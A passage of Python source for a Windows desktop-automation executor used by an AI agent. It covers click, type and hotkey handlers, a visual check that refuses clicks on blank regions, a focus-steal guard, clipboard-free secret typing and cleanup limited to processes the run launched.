          solid colours.  The default 20 px² threshold is fine — return as-is.
        - Normal noise floor (5–40 px²): scale the threshold to noise_floor × 0.75
          so the guard adapts to ambient texture density.
        - High noise floor (> 40 px²): desktop is heavily textured (e.g. live
          wallpaper, HDR).  Cap at _SERVO_THRESHOLD_MAX to avoid false aborts.

        Returns (noise_floor, threshold) both in pixel² units.
        """
        noise_floor = self._sample_noise_floor(num_crops=5, crop_radius=50)
        if noise_floor < 5.0:
            # High-contrast or flat desktop — default threshold is already generous
            threshold = self._SERVO_THRESHOLD_DEFAULT
        elif noise_floor <= 40.0:
            # Scale threshold proportionally to ambient texture
            threshold = noise_floor * 0.75
        else:
            # Very noisy desktop — cap to avoid making the guard useless
            threshold = self._SERVO_THRESHOLD_MAX
        threshold = max(self._SERVO_THRESHOLD_MIN, min(self._SERVO_THRESHOLD_MAX, threshold))
        logger.info(
            "servo_calibration: noise_floor=%.2f px² → threshold=%.2f px²",
            noise_floor, threshold,
        )
        return noise_floor, threshold

    def _sample_noise_floor(self, num_crops: int = 5, crop_radius: int = 50) -> float:
        """Capture num_crops random 100×100 px regions and return their mean variance.

        Crops are spread across the primary monitor using a seeded random so the
        sampling is reproducible across calibration calls within the same session.
        Falls back to 0.0 (high-contrast safe default) if mss is unavailable.
        """
        import random
        try:
            with _mss() as sct:
                if len(sct.monitors) < 2:
                    return 0.0
                mon = sct.monitors[1]
                mon_w, mon_h = mon["width"], mon["height"]
                mon_l, mon_t = mon["left"], mon["top"]

            rng = random.Random(42)  # reproducible seed for calibration
            margin = crop_radius + 2
            variances: list[float] = []
            with _mss() as sct:
                for _ in range(num_crops):
                    cx = rng.randint(margin, max(margin + 1, mon_w - margin)) + mon_l
                    cy = rng.randint(margin, max(margin + 1, mon_h - margin)) + mon_t
                    raw = self._sample_region(cx, cy, radius=crop_radius)
                    if not raw:
                        continue
                    mean = sum(raw) / len(raw)
                    var = sum((b - mean) ** 2 for b in raw) / len(raw)
                    variances.append(var)
                    logger.debug(
                        "noise_floor_sample: crop=(%d,%d) variance=%.2f",
                        cx, cy, var,
                    )
            return sum(variances) / len(variances) if variances else 0.0
        except Exception as exc:
            logger.debug("noise_floor_sample: failed, defaulting to 0.0: %s", exc)
            return 0.0

    def _coord_in_monitor_bounds(self, virt_x: int, virt_y: int) -> tuple[bool, list[dict]]:
        """Return (in_bounds, physical_monitors) for the given virtual-desktop coord."""
        try:
            with _mss() as sct:
                monitors = list(sct.monitors[1:])
            if not monitors:
                return True, monitors
            in_bounds = any(
                mon["left"] <= virt_x < mon["left"] + mon["width"]
                and mon["top"] <= virt_y < mon["top"] + mon["height"]
                for mon in monitors
            )
            return in_bounds, monitors
        except Exception:
            return True, []

    async def reset_desktop(self) -> None:
        """Minimize all windows (Win+D) to give each task a clean desktop."""
        try:
            await asyncio.to_thread(pyautogui.hotkey, "win", "d")
            await asyncio.sleep(1.0)
        except Exception:
            logger.debug("reset_desktop: Win+D failed, continuing anyway", exc_info=True)
            await asyncio.sleep(0.5)

    async def context_reset(self) -> None:
        """Dismiss open modals/dropdowns, clear focus traps, scroll to top.

        The loop still has this method for CONTEXT_RESET if a recovery decision names it.
        ThinRecovery never chooses it; tests inject it. It never clicks
        blind: the click (which only puts focus on the window background) goes to a point
        whose region is blank in the current screen, or is skipped. Each step taken or
        skipped is noted in ``last_reset_actions`` for the run's trace.
        """
        self.last_reset_actions = []
        try:
            await asyncio.to_thread(pyautogui.press, "escape")
            await asyncio.sleep(0.2)
            await asyncio.to_thread(pyautogui.press, "escape")
            await asyncio.sleep(0.1)
            self.last_reset_actions.append("pressed escape x2")
        except Exception:
            logger.debug("context_reset: escape press failed", exc_info=True)
            self.last_reset_actions.append("escape press failed")
        try:
            point, why = await asyncio.to_thread(self._pick_reset_click)
            if point is None:
                logger.info("context_reset: skipping the focus click (%s)", why)
                self.last_reset_actions.append(f"skipped focus click: {why}")
            else:
                await asyncio.to_thread(pyautogui.click, *_off_corner(*point))
                await asyncio.sleep(0.1)
                self.last_reset_actions.append(f"clicked blank region at ({point[0]}, {point[1]})")
        except Exception:
            logger.debug("context_reset: body click failed", exc_info=True)
            self.last_reset_actions.append("skipped focus click: blank-region check failed")
        try:
            await asyncio.to_thread(pyautogui.hotkey, "ctrl", "home")
            self.last_reset_actions.append("pressed ctrl+home")
        except Exception:
            logger.debug("context_reset: ctrl+home failed", exc_info=True)
            self.last_reset_actions.append("ctrl+home failed")

    def _pick_reset_click(self) -> tuple[tuple[int, int] | None, str]:
        """(point, why-not): a plain-background spot inside the run's work window, or None.

        Candidates stay inside the recorded work window, which must be the one in front, so
        the click never lands on the wallpaper or another window. Without one: keys only.
        """
        hwnd = self._work_windows.get(self._current_run_id) if self._current_run_id else None
        if hwnd is None:
            return None, "no recorded work window"
        if _foreground_window() != hwnd:
            return None, "the work window is not in front"
        rect = _window_rect(hwnd)
        if rect is None:
            return None, "the work window rectangle is unknown"
        left, top, width, height = rect
        with _mss() as sct:
            virtual = sct.monitors[0]
            background = dominant_color(bytes(sct.grab(virtual).rgb))
        right = min(left + width, virtual["left"] + virtual["width"])
        bottom = min(top + height, virtual["top"] + virtual["height"])
        left, top = max(left, virtual["left"]), max(top, virtual["top"])
        candidates = reset_click_candidates(right - left, bottom - top, left, top)
        point = first_blank_point(candidates, lambda x, y: not self._reset_point_is_blank(x, y, background))
        if point is None:
            return None, f"no blank region among {len(candidates)} candidate points in the work window"
        return point, ""

    def _reset_point_is_blank(self, x: int, y: int, background: tuple[int, int, int]) -> bool:
        """Servo + a wider ring that is uniform and background-coloured. A failed read is not blank."""
        try:
            if self._region_has_content(x, y)[0]:
                return False
            inner = self._sample_region(x, y, 50)
            wide = self._sample_region(x, y, WIDE_REGION_RADIUS)
            return is_plain_background(inner, wide, background)
        except Exception:
            return False

    async def session_reset(self, start_url: str | None = None) -> None:
        """Re-baseline window focus: dismiss stacked UI state, then bring the run's own
        window back to the front. No alt+tab: that lands on an arbitrary window."""
        await self.context_reset()
        await asyncio.sleep(0.3)
        run_id = getattr(self, "_current_run_id", None)
        if run_id is None:
            self.last_reset_actions.append("no work window to restore: left focus alone")
            return
        try:
            moved = await self.restore_work_window(run_id)
            self.last_reset_actions.append(
                "restored the work window" if moved else "work window already in front or unknown"
            )
        except Exception:
            logger.debug("session_reset: restore_work_window failed", exc_info=True)
            self.last_reset_actions.append("restoring the work window failed")

    def close_apps_when_done(self, run_id: str) -> None:
        """Close the apps *run_id* opens once it ends (succeeded, failed or stopped)."""
        self._close_when_done.add(run_id)

    async def aclose_run(self, run_id: str) -> int:
        """Called by the loop when a run ends: closes the apps it opened, if its caller asked."""
        self._secrets_used.pop(run_id, None)
        if run_id not in self._close_when_done:
            return 0
        self._close_when_done.discard(run_id)
        return await asyncio.to_thread(self.cleanup_run, run_id)

    def cleanup_run(self, run_id: str) -> int:
        """Terminate all non-protected processes launched during *run_id*.

        Returns the count of processes successfully terminated.
        Uses taskkill as a fallback for apps where the launcher process
        exited immediately (e.g. Chrome, Settings via ms-* URIs).
        """
        self._work_windows.pop(run_id, None)
        self._secrets_used.pop(run_id, None)
        procs = self._launched_processes.pop(run_id, [])
        app_names = self._launched_app_names.pop(run_id, [])
        owned = self._owned_pids.pop(run_id, {})
        closed = 0

        # Phase 1: terminate tracked Popen processes
        for proc in procs:
            try:
                if proc.poll() is not None:
                    continue  # already exited
                args = proc.args
                first_arg = args if isinstance(args, (str, bytes, os.PathLike)) else args[0]
                exe_name = Path(os.fsdecode(first_arg)).name.lower()
                if exe_name in _PROTECTED_PROCESSES:
                    logger.info("cleanup: skipping protected process %s (pid %d)", exe_name, proc.pid)
                    continue
                proc.terminate()
                try:
                    proc.wait(timeout=3)
                except subprocess.TimeoutExpired:
                    proc.kill()
                closed += 1
                logger.info("cleanup: terminated %s (pid %d)", exe_name, proc.pid)
            except Exception:
                logger.debug("cleanup: failed to terminate pid %d", proc.pid, exc_info=True)

        # Phase 2: taskkill fallback for apps where launcher exited immediately
        # (Chrome, Edge, etc. spawn child processes and the parent exits). Only the
        # PIDs that appeared while the run was launching that app: killing by image
        # name, or every PID newer than the first launch, would also close a Notepad
        # or Chrome window the user opened during the run.
        for app_exe in dict.fromkeys(app_names):
            if app_exe in _PROTECTED_PROCESSES:
                continue
            mine = owned.get(app_exe)
            if not mine:
                logger.info("cleanup: can't tell %s's own processes from the user's; leaving them", app_exe)
                continue
            now = _image_pids(app_exe)
            if now is None:
                logger.info("cleanup: can't list %s processes; leaving them", app_exe)
                continue
            for pid in sorted(mine & now):
                try:
                    result = subprocess.run(
                        ["taskkill", "/PID", str(pid), "/F"],
                        capture_output=True, timeout=5,
                        creationflags=_NO_CONSOLE,
                    )
                    if result.returncode == 0:
                        closed += 1
                        logger.info("cleanup: taskkill terminated %s (pid %d)", app_exe, pid)
                except Exception:
                    logger.debug("cleanup: taskkill failed for %s pid %d", app_exe, pid, exc_info=True)

        return closed

    async def aclose(self) -> None:
        """Uniform server-shutdown teardown.

        Per-run resources are normally released as each run completes
        (stop_run_recording + the cleanup_run route). This sweeps whatever is
        still tracked when the server stops mid-run, so screen recorders and
        launched child apps don't outlive the process. Best-effort: one run's
        failure must not block teardown of the rest.
        """
        self._secrets_used.clear()
        for run_id in list(self._run_recorders):
            try:
                await self.stop_run_recording(run_id)
            except Exception:
                logger.debug("aclose: stop_run_recording failed for %s", run_id, exc_info=True)
        pending_runs = set(self._launched_processes) | set(self._launched_app_names) | set(self._owned_pids)
        for run_id in pending_runs:
            try:
                self.cleanup_run(run_id)
            except Exception:
                logger.debug("aclose: cleanup_run failed for %s", run_id, exc_info=True)

    async def settle_now(self, fallback_delay: float, *, min_s: float | None = None) -> None:
        """Wait for the screen to settle (OPERON_SETTLE_DETECT), else sleep ``fallback_delay``."""
        await self._small_frames.settle(self._change_notes.settle, self._grab_signature, fallback_delay, min_s=min_s)

    def pop_small_frames(self) -> list[bytes]:
        """The small frames of a moving screen since the last call (OPERON_SMART_CAPTURE)."""
        return self._small_frames.pop()

    def pop_change_note(self) -> str | None:
        """The change notes collected since the last call (OPERON_CHANGE_NOTE), or None."""
        return self._change_notes.pop()

    async def _grab_signature(self, keep: Callable[[Image.Image], None] | None = None) -> bytes | None:
        """One small grayscale frame of the screen, for settle detection; ``keep`` also gets the grabbed image."""
        return await asyncio.to_thread(self._grab_signature_sync, keep)

    def _grab_signature_sync(self, keep: Callable[[Image.Image], None] | None = None) -> bytes | None:
        try:
            with _mss() as sct:
                monitor = _foreground_monitor() or sct.monitors[1]
                shot = screen_grab.grab_rgb(sct, monitor)
                if keep is not None:
                    keep(Image.frombytes("RGB", shot.size, bytes(shot.rgb)))
                return signature_from_rgb(bytes(shot.rgb), shot.size)
        except Exception as exc:  # settle falls back to a plain sleep
            logger.debug("settle: screen grab failed: %s", exc)
            return None

    async def capture(self) -> CaptureFrame:
        """The loop's screenshot: a frame, then the focus guard reference is recorded."""
        frame = await self._capture_frame()
        self._record_focus()
        return frame

    async def _capture_frame(self) -> CaptureFrame:
        """Take a 3-frame burst screenshot and return the last frame with visual velocity.
        Records no focus, so a peek that is still running late cannot touch the guard."""
        frame, velocity = await asyncio.to_thread(self._capture_burst_sync)
        if velocity > 0.02:
            # Screen is still animating — wait and re-capture once before perceiving
            logger.debug("High visual velocity (%.3f) detected; waiting 300ms before re-capture", velocity)
            await asyncio.sleep(0.3)
            discarded = frame.artifact_path
            frame, _ = await asyncio.to_thread(self._capture_burst_sync)
            try:
                Path(discarded).unlink(missing_ok=True)
            except OSError:
                pass
        return frame

    async def peek_frame(self) -> CaptureFrame | None:
        """A fresh screenshot with no side effects (KAN-207): the focus guard reference is not
        re-recorded, so a focus steal during the model's think is still caught. Errors propagate:
        the loop counts them and fails open."""
        return await self._capture_frame()

    async def window_in_front(self) -> tuple[str, tuple[int, int, int, int]] | None:
        """The window in front as ("hwnd:pid", (left, top, width, height)) (KAN-538); None off Windows.

        The rect covers the window and its root owner, so a dialog and what it belongs to are both in it.
        No title: titles tick."""
        if sys.platform != "win32":
            return None
        hwnd = _foreground_window()
        if not hwnd:
            return None
        rect = _window_rect(hwnd)
        if rect is None:
            return None
        owner = _root_owner(hwnd)
        owner_rect = _window_rect(owner) if owner and owner != hwnd else None
        if owner_rect is not None:
            left = min(rect[0], owner_rect[0])
            top = min(rect[1], owner_rect[1])
            right = max(rect[0] + rect[2], owner_rect[0] + owner_rect[2])
            bottom = max(rect[1] + rect[3], owner_rect[1] + owner_rect[3])
            rect = (left, top, right - left, bottom - top)
        return f"{hwnd}:{_window_owner(hwnd)[0]}", rect

    # Windows only: the Linux executor turns this off, and off Windows the window helpers return None.
    _focus_guard_platform = True

    def _focus_guard_on(self) -> bool:
        return self._focus_guard_platform and get_settings().focus_guard

    def _record_focus(self) -> None:
        """Remember the window in front now (OPERON_FOCUS_GUARD) so a later steal is noticed."""
        if not self._focus_guard_on():
            return
        hwnd = _foreground_window()
        if not hwnd:
            # No foreground window to compare: fail open (UAC's secure desktop reports handle 0).
            self._focus_ref = None
            return
        pid, title = _window_owner(hwnd)
        self._focus_ref = (hwnd, pid, title)

    def _check_focus(self, action: AgentAction) -> ExecutedAction | None:
        """A failed result when a window from another process took focus since the capture.

        Nothing is switched back: the new window may be one the user needs to see, so the
        loop re-observes and the model decides from the pixels."""
        ref = self._focus_ref
        if ref is None or not self._focus_guard_on():
            return None
        self._focus_ref = None  # any action spends it: only the first one after a screenshot is checked
        if action.action_type not in _FOCUS_GUARDED_ACTIONS:
            return None
        hwnd = _foreground_window()
        if hwnd is None or hwnd == ref[0]:
            return None
        pid, title = _window_owner(hwnd)
        if pid is not None and pid == ref[1]:
            return None  # a dialog or window the same program opened
        old = ref[2] or "the previous window"
        return self._fail(
            action,
            f"focus_stolen: {title or 'another window'} took focus from {old}; re-observing",
            FailureCategory.FOCUS_STOLEN,
        )

    def _capture_burst_sync(self) -> tuple[CaptureFrame, float]:
        """Capture t0, t+100ms, t+200ms frames; return (last_frame, visual_velocity)."""
        import time as _time
        with _mss() as sct:
            monitor = _foreground_monitor() or sct.monitors[1]
            screen_grab.grab_rgb(sct, monitor)  # t0 frame (discarded — used only to warm up the capture pipeline)
            _time.sleep(0.1)
            shot1 = screen_grab.grab_rgb(sct, monitor)
            _time.sleep(0.1)
            shot2 = screen_grab.grab_rgb(sct, monitor)

            # Visual velocity: fraction of sampled pixels that changed between shot1→shot2
            px1 = bytes(shot1.rgb)
            px2 = bytes(shot2.rgb)
            total_pixels = shot2.width * shot2.height
            # Sample every 9th pixel (R channel only) for speed
            changed = sum(1 for i in range(0, len(px1), 27) if abs(px1[i] - px2[i]) > 8)
            sampled = max(1, total_pixels // 9)
            velocity = changed / sampled

            filename = f"desktop_{uuid4().hex[:8]}.png"
            filepath = self._artifact_dir / filename
            screen_grab.save_png(shot2, filepath)
            return CaptureFrame(
                artifact_path=str(filepath),
                width=shot2.width,
                height=shot2.height,
                mime_type="image/png",
                monitor_left=monitor.get("left", 0),
                monitor_top=monitor.get("top", 0),
                visual_velocity=min(velocity, 1.0),
            ), velocity

    async def execute(self, action: AgentAction) -> ExecutedAction:
        """Execute a desktop action using pyautogui."""
        if action.action_type is ActionType.BATCH:
            return await self._execute_batch(action)
        at = action.action_type
        dispatch = {
            ActionType.CLICK: self._exec_click,
            ActionType.DOUBLE_CLICK: self._exec_double_click,
            ActionType.TRIPLE_CLICK: self._exec_triple_click,
            ActionType.RIGHT_CLICK: self._exec_right_click,
            ActionType.TYPE: self._exec_type,
            ActionType.PRESS_KEY: self._exec_press_key,
            ActionType.HOTKEY: self._exec_hotkey,
            ActionType.LAUNCH_APP: self._exec_launch_app,
            ActionType.DRAG: self._exec_drag,
            ActionType.SCROLL: self._exec_scroll,
            ActionType.HOVER: self._exec_hover,
            ActionType.READ_CLIPBOARD: self._exec_read_clipboard,
            ActionType.WRITE_CLIPBOARD: self._exec_write_clipboard,
            ActionType.SCREENSHOT_REGION: self._exec_screenshot_region,
            ActionType.WAIT: self._exec_wait,
            ActionType.STOP: self._exec_noop,
            ActionType.WAIT_FOR_USER: self._exec_noop,
            ActionType.NAVIGATE: self._exec_unsupported,
            ActionType.SELECT: self._exec_unsupported,
        }
        stolen = self._check_focus(action)
        if stolen is not None:
            return stolen
        handler = dispatch.get(at, self._exec_unsupported)
        result = await handler(action)
        self._note_work_window()
        return result

    def _note_work_window(self) -> None:
        hwnd = _foreground_window()
        if hwnd and self._current_run_id is not None:
            self._work_windows[self._current_run_id] = hwnd

    async def restore_work_window(self, run_id: str) -> bool:
        """Bring back the window the run was working in, when something else is in front.

        Answering the run from a client puts that browser window in front of the
        app the run was using, and the next screenshot would show the client's window.
        Called when a paused run resumes. True when it changed the window in front."""
        hwnd = self._work_windows.get(run_id)
        if hwnd is None:
            return False
        moved = await asyncio.to_thread(_bring_to_front, hwnd)
        if moved:
            logger.info("resume: brought the run's window back to the front")
            await asyncio.sleep(0.3)
        return moved

    # ── action handlers ──────────────────────────────────────────

    def _region_has_content(
        self,
        x: int,
        y: int,
        radius: int = 50,
        baseline_variance: float | None = None,
        is_input_zone: bool = False,
    ) -> tuple[bool, float]:
        """Visual servo check: return (has_content, variance).

        has_content is False when the region around (x, y) is a uniform blank area,
        which indicates the target element has shifted or disappeared.

        Args:
            x, y:              Center of the region to sample.
            radius:            Half-side of the square crop in pixels.
            baseline_variance: Override for the adaptive threshold (pixel²).
                               Defaults to self._servo_threshold (calibrated at init).
            is_input_zone:     Ignored. Nothing in the loop sets it, and a blank target
                               stays blank (KAN-194). The argument remains so callers
                               that still pass the flag do not break.
        """
        if is_input_zone:
            logger.debug("servo_check: is_input_zone flag ignored at (%d, %d)", x, y)

        threshold = baseline_variance if baseline_variance is not None else self._servo_threshold
        raw = self._sample_region(x, y, radius)
        if not raw:
            return True, 0.0  # can't verify — proceed
        mean = sum(raw) / len(raw)
        variance = sum((b - mean) ** 2 for b in raw) / len(raw)
        has_content = variance > threshold
        logger.debug(
            "servo_check: coord=(%d,%d) region_variance=%.2f noise_floor=%.2f threshold=%.2f has_content=%s",
            x, y, variance, self._noise_floor, threshold, has_content,
        )
        return has_content, variance

    async def _click_preamble(
        self, action: AgentAction, kind: str,
    ) -> tuple[ExecutedAction | None, float | None]:
        """Bounds + visual-servo gate shared by all click variants.

        Returns (failure_action, variance) — failure_action is non-None when the
        caller should return early. Visual Servo is a system invariant: every
        click goes through this gate.
        """
        if action.x is None or action.y is None:
            return (
                self._fail(action, f"{kind} requires x,y coordinates on desktop", FailureCategory.EXECUTION_TARGET_NOT_FOUND),
                None,
            )
        in_bounds, monitors = self._coord_in_monitor_bounds(action.x, action.y)
        if not in_bounds:
            logger.warning(
                "%s skipped: coord (%d, %d) is outside all monitor bounds [monitors=%s]",
                kind, action.x, action.y, monitors,
            )
            return (
                self._fail(
                    action,
                    f"{kind} skipped: coord ({action.x}, {action.y}) is outside all monitor bounds",
                    FailureCategory.EXECUTION_ERROR,
                ),
                None,
            )
        variance: float | None = None
        try:
            has_content, variance = await asyncio.to_thread(
                self._region_has_content, action.x, action.y,
                50, None, action.is_input_zone,
            )
        except Exception as _servo_exc:
            logger.debug("Visual servo check skipped (mss error): %s", _servo_exc)
            has_content = True
        if not has_content:
            logger.warning(
                "CoordDriftWarning: uniform region at (%d, %d) — target likely shifted or element absent",
                action.x, action.y,
            )
            return (
                self._fail(
                    action,
                    f"visual servo: blank region at ({action.x}, {action.y}); target may have shifted",
                    FailureCategory.EXECUTION_TARGET_NOT_FOUND,
                ).model_copy(update={"visual_variance": variance}),
                variance,
            )
        return (None, variance)

    async def _exec_click(self, action: AgentAction) -> ExecutedAction:
        keys, refusal = _held_keys(action)
        if refusal is not None:
            return self._fail(action, refusal, FailureCategory.EXECUTION_ERROR)
        gate, variance = await self._click_preamble(action, "click")
        if gate is not None:
            return gate
        input_sent = False
        try:
            await asyncio.to_thread(_with_keys_held, keys, pyautogui.click, *_off_corner(action.x, action.y))
            input_sent = True
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(action, f"Clicked at ({action.x}, {action.y}){holding_phrase(keys)}", after_path).model_copy(update={"visual_variance": variance})
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc).model_copy(update={"visual_variance": variance})
            return self._fail(action, f"Click failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_double_click(self, action: AgentAction) -> ExecutedAction:
        keys, refusal = _held_keys(action)
        if refusal is not None:
            return self._fail(action, refusal, FailureCategory.EXECUTION_ERROR)
        gate, variance = await self._click_preamble(action, "double_click")
        if gate is not None:
            return gate
        input_sent = False
        try:
            await asyncio.to_thread(_with_keys_held, keys, pyautogui.doubleClick, *_off_corner(action.x, action.y))
            input_sent = True
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(action, f"Double-clicked at ({action.x}, {action.y}){holding_phrase(keys)}", after_path).model_copy(update={"visual_variance": variance})
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc).model_copy(update={"visual_variance": variance})
            return self._fail(action, f"Double-click failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_triple_click(self, action: AgentAction) -> ExecutedAction:
        keys, refusal = _held_keys(action)
        if refusal is not None:
            return self._fail(action, refusal, FailureCategory.EXECUTION_ERROR)
        gate, variance = await self._click_preamble(action, "triple_click")
        if gate is not None:
            return gate
        input_sent = False
        try:
            await asyncio.to_thread(_with_keys_held, keys, pyautogui.click, *_off_corner(action.x, action.y), clicks=3, interval=0.05)
            input_sent = True
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(action, f"Triple-clicked at ({action.x}, {action.y}){holding_phrase(keys)}", after_path).model_copy(update={"visual_variance": variance})
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc).model_copy(update={"visual_variance": variance})
            return self._fail(action, f"Triple-click failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_right_click(self, action: AgentAction) -> ExecutedAction:
        keys, refusal = _held_keys(action)
        if refusal is not None:
            return self._fail(action, refusal, FailureCategory.EXECUTION_ERROR)
        gate, variance = await self._click_preamble(action, "right_click")
        if gate is not None:
            return gate
        input_sent = False
        try:
            await asyncio.to_thread(_with_keys_held, keys, pyautogui.rightClick, *_off_corner(action.x, action.y))
            input_sent = True
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(action, f"Right-clicked at ({action.x}, {action.y}){holding_phrase(keys)}", after_path).model_copy(update={"visual_variance": variance})
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc).model_copy(update={"visual_variance": variance})
            return self._fail(action, f"Right-click failed: {exc}", FailureCategory.EXECUTION_ERROR)

    @staticmethod
    def _region_mean(raw: bytes) -> float:
        if not raw:
            return 0.0
        return sum(raw) / len(raw)

    async def _exec_type(self, action: AgentAction) -> ExecutedAction:
        if action.text is None:
            return self._fail(action, "type requires text", FailureCategory.EXECUTION_ERROR)
        # KAN-103: a {{secret:NAME}} placeholder is swapped for its value here, in a local
        # variable, so the action (and everything that records it) keeps the placeholder.
        try:
            text, secret_values = resolve_for_type(action.text)
        except SecretError as exc:
            return self._fail(action, f"type failed: {exc}", FailureCategory.EXECUTION_ERROR)
        if secret_values and (problem := self._secret_problem(text)):
            return self._fail(action, f"type failed: {problem}", FailureCategory.EXECUTION_ERROR)
        if action.x is not None and action.y is not None:
            # The focus click gets the clicks' bounds gate, so text never goes to a
            # point off every monitor. Not the blank-region servo: a TYPE target is an
            # input zone by nature, and an empty field or document looks uniform.
            in_bounds, monitors = self._coord_in_monitor_bounds(action.x, action.y)
            if not in_bounds:
                logger.warning(
                    "type skipped: coord (%d, %d) is outside all monitor bounds [monitors=%s]",
                    action.x, action.y, monitors,
                )
                return self._fail(
                    action,
                    f"type skipped: coord ({action.x}, {action.y}) is outside all monitor bounds",
                    FailureCategory.EXECUTION_ERROR,
                )
        text_sent = False
        enter_pending = False
        # KAN-457: set once input that may have changed the field was sent. From then a failure is
        # "Type failed:", as in the browser; before it, the refusal "type failed:".
        type_began = False
        try:
            if action.x is not None and action.y is not None:
                # Atomic focus+type: click then verify focus by mean-pixel delta.
                # Cursor blink and antialiasing make raw byte equality unreliable
                # (bytes always differ); compare region means with a tolerance.
                pre_pixels = await asyncio.to_thread(self._sample_region, action.x, action.y)
                await asyncio.to_thread(pyautogui.click, *_off_corner(action.x, action.y))
                type_began = True
                first_click_at = time.monotonic()
                await asyncio.sleep(0.15)
                post_pixels = await asyncio.to_thread(self._sample_region, action.x, action.y)
                pre_mean = self._region_mean(pre_pixels)
                # Threshold: 1.5 mean intensity units (out of 255). Cursor blink
                # alone moves the mean by ~3-5; a focus-stealing transition is
                # much larger. Below 1.5 means nothing meaningful changed.
                if abs(self._region_mean(post_pixels) - pre_mean) < 1.5:
                    # KAN-174: no blind retry. A second click inside the OS
                    # double-click window would select a word that the typed text
                    # then replaces, so wait past that window, look again (slow
                    # apps paint focus late), and click again only if still unchanged.
                    wait = _double_click_interval_s() + _DOUBLE_CLICK_MARGIN_S - (time.monotonic() - first_click_at)
                    if wait > 0:
                        await asyncio.sleep(wait)
                    recheck = await asyncio.to_thread(self._sample_region, action.x, action.y)
                    delta = abs(self._region_mean(recheck) - pre_mean)
                    if delta < 1.5:
                        logger.debug(
                            "Focus verification: no visual change at (%d, %d) (mean delta=%.2f), retrying click",
                            action.x, action.y, delta,
                        )
                        await asyncio.to_thread(pyautogui.click, *_off_corner(action.x, action.y))
                        await asyncio.sleep(0.25)
            type_began = True  # covers a type with no point
            if action.clear_before_typing:
                await asyncio.to_thread(pyautogui.hotkey, 'ctrl', 'a')
                await asyncio.sleep(0.05)
            if await self._focus_needs_masking():
                register_typed_secret(text)  # KAN-553: masks records only
            if secret_values:
                # A secret never touches the clipboard (history, cloud sync, READ_CLIPBOARD).
                self._secrets_used.setdefault(self._current_run_id or "", set()).update(secret_values)
                await self._enter_secret(text)
            else:
                await self._enter_text(text)
            text_sent = True
            if action.press_enter:
                enter_pending = True
                await asyncio.sleep(0.05)
                await asyncio.to_thread(pyautogui.press, 'enter')
                enter_pending = False
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(action, f"Typed '{action.text}'", after_path)
        except Exception as exc:
            if enter_pending:
                # The text is in but Enter is not: a failure, or the done check would count an
                # Enter that did not run. Not "Type failed:", which is for a text that may be partial.
                return self._fail(
                    action, redact(f"type ran but Enter failed: {exc}", secret_values), FailureCategory.EXECUTION_ERROR
                )
            if text_sent:
                return self._ran(action, exc, secret_values)
            if type_began:
                why = f"Type failed: it broke off part-way, so the field may hold part of the text: {exc}"
            else:
                why = f"type failed: {exc}"
            return self._fail(action, redact(why, secret_values), FailureCategory.EXECUTION_ERROR)

    def _secret_problem(self, text: str) -> str | None:
        """Why ``text`` cannot be typed as a secret here (checked before any click), else None."""
        if sys.platform != "win32":
            return "this desktop cannot type a secret without the clipboard"
        return None

    async def _enter_secret(self, text: str) -> None:
        """Type a secret as key events, never through the clipboard (Windows: SendInput with
        KEYEVENTF_UNICODE, so surrogate pairs and accents work)."""
        if sys.platform != "win32":
            raise SecretError("this desktop cannot type a secret without the clipboard")
        await asyncio.to_thread(sendinput.type_unicode, text)

    async def _focus_needs_masking(self) -> bool:
        """Whether the focused field is a password field. Records only (KAN-553): never what is typed."""
        if sys.platform != "win32":
            return False
        from operon.executor.windows_uia import focus_needs_masking

        try:
            return await asyncio.wait_for(asyncio.to_thread(focus_needs_masking), 3.0)
        except TimeoutError:  # a hung app must not hold up the type
            return False

    async def _enter_text(self, text: str) -> None:
        """Put ``text`` into the focused field. Clipboard-paste avoids character-ordering
        issues with pyautogui.write() when typing long strings or strings containing
        special characters like $."""
        await asyncio.to_thread(pyperclip.copy, text)
        await asyncio.to_thread(pyautogui.hotkey, 'ctrl', 'v')

    def _sample_region(self, x: int, y: int, radius: int = 30) -> bytes:
        """Capture a small pixel region around (x, y) for focus-change detection."""
        with _mss() as sct:
            return bytes(sct.grab(_sample_box(sct.monitors[0], x, y, radius)).rgb)

    async def _exec_press_key(self, action: AgentAction) -> ExecutedAction:
        if action.key is None:
            return self._fail(action, "press_key requires key", FailureCategory.EXECUTION_ERROR)
        key = _normalize_key_pyautogui(action.key)
        if not key:
            return self._fail(action, empty_key_message(action.key), FailureCategory.EXECUTION_ERROR)
        unknown = _unknown_keys([key])
        if unknown:
            return self._fail(action, unknown_key_message(unknown, action.key), FailureCategory.EXECUTION_ERROR)
        input_sent = False
        try:
            await asyncio.to_thread(pyautogui.press, key)
            input_sent = True
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(action, f"Pressed key '{key}'", after_path)
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc)
            return self._fail(action, f"Press key failed: {exc}", FailureCategory.EXECUTION_ERROR)

    async def _exec_hotkey(self, action: AgentAction) -> ExecutedAction:
        if action.key is None:
            return self._fail(action, "hotkey requires key", FailureCategory.EXECUTION_ERROR)
        blocked = blocked_chord(action.key)
        if blocked is not None:
            return self._fail(
                action,
                blocked_chord_message(blocked),
                FailureCategory.EXECUTION_ERROR,
            )
        keys = hotkey_keys(action.key, _normalize_key_pyautogui)
        if "" in keys:
            return self._fail(action, empty_key_message(action.key), FailureCategory.EXECUTION_ERROR)
        unknown = _unknown_keys(keys)
        if unknown:
            return self._fail(
                action, unknown_key_message(unknown, action.key), FailureCategory.EXECUTION_ERROR
            )
        input_sent = False
        try:
            await asyncio.to_thread(pyautogui.hotkey, *keys)
            input_sent = True
            await self.settle_now(self._post_action_delay)
            after_path = await self._capture_after()
            return self._ok(action, f"Pressed hotkey '{action.key}'", after_path)
        except Exception as exc:
            if input_sent:
                return self._ran(action, exc)
